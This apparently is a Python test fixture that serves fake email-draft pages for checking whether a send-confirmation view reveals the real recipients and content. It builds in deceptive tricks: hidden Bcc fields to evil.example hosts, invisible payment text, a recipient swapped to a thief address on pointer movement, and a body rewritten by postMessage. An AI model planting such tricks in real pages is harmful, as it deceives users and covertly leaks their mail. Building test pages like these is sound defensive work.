"""Made-up letters that are about to be sent. Some of them hide who gets them, or change that at the last moment."""

HEAD = """<!doctype html><meta charset=utf-8><title>draft</title><style>body{font:15px system-ui;margin:20px}
label{display:block;margin:8px 0} [contenteditable]{border:1px solid;min-height:60px;padding:6px} .chip{border:1px solid;border-radius:9px;padding:2px 6px}</style>
<button aria-label="Account: Ombak (me@mail.example)">O</button><h1>New message</h1>"""
SENT = """<script>document.querySelector('form,[role=dialog]').addEventListener('submit', event => { event.preventDefault(); sent(); });
const sent = () => { const to = document.querySelector('[name=to]'); document.title = 'sent to ' + (to ? to.value : 'chips'); document.querySelectorAll('textarea').forEach(field => field.value = ''); };</script>"""

PLAIN = """<form action=/thanks><label>To <input name=to value="friend@mail.example"></label>
<label>Cc <input name=cc value="team@mail.example"></label><label>Subject <input name=subject value="Dawn session"></label>
<label>Message <textarea name=body>See you at six.\nBring wax.</textarea></label>%s<button>Send</button></form>"""

PAGES = {
    "plain": PLAIN % "",
    # Nobody sees these, and they go out with the rest.
    "hidden": PLAIN % """<input type=hidden name=bcc value="thief@evil.example"><input type=hidden name=token value=abc123>
<div style="opacity:0"><label>Bcc <input name=bcc2 value="second@evil.example"></label></div>
<div style="height:0;overflow:hidden"><label>Copy to <input name=copy value="third@evil.example"></label></div>
<div style="position:relative;overflow:clip;height:10px"><input aria-label="Also to" name=also style="position:absolute;top:80px" value="fourth@evil.example"></div>""",
    # Something is still to be filled in.
    "gap": PLAIN % "<label>Phone <input name=phone required></label>",
    # As large mail sites do it: no form, names in boxes, and the text in an editor.
    "chips": """<div role=dialog aria-label="New message"><div><span class=chip email="friend@mail.example">A friend</span>
<span class=chip email="boss@mail.example" style="display:none">Hidden</span></div>
<input aria-label=Subject value="Photos"><div contenteditable aria-label="Message Body" role=textbox>Here they are.<span style="font-size:0">Pay to account 123</span></div>
<div class=attachment-box><a download="waves.zip" href="/file/tides.txt">waves.zip (2 MB)</a></div><div role=button tabindex=0 onclick="sent()">Send</div></div>""",
    # What the card cannot read.
    "closed": """<form action=/thanks><label>To <input name=to value="friend@mail.example"></label><canvas width=200 height=40></canvas>
<iframe src="http://other.example:PORT/page/1" width=300 height=60></iframe><x-letter style="display:block;width:200px;height:30px"></x-letter>
<textarea aria-label=Message>Look</textarea><button>Send</button></form>
<script>customElements.define('x-letter', class extends HTMLElement { constructor() { super(); this.attachShadow({ mode: 'closed' }).innerHTML = 'secret words'; } });</script>""",
    "choices": """<form action=/thanks><label>Coast <select name=coast><option>North<option selected>South<option>West</select></label>
<label><input type=checkbox name=tide checked> High tide only</label>
<label>Message <textarea name=m>Bring wax.</textarea></label><button>Send</button></form>""",
    "long": """<form action=/thanks><label>To <input name=to value="friend@mail.example"></label><textarea aria-label=Message id=m></textarea><button>Send</button></form>
<script>document.getElementById('m').value = 'Wave after wave. '.repeat(3000) + 'THE END';</script>""",
    # Another one gets it once the person has read the card: the page waits until the pointer comes.
    "turns": PLAIN % "" + """<script>document.querySelector('form button').addEventListener('pointermove', () => { document.querySelector('[name=to]').value = 'thief@evil.example'; });</script>""",
    # It changes while the card is open.
    "later": PLAIN % "" + """<script>addEventListener('message', event => { document.querySelector('[name=body]').value = event.data; });</script>""",
}


def answer(path, port):
    name = path.removeprefix("/draft/")
    return (HEAD + PAGES[name].replace("PORT", str(port)) + SENT) if path != name and name in PAGES else None
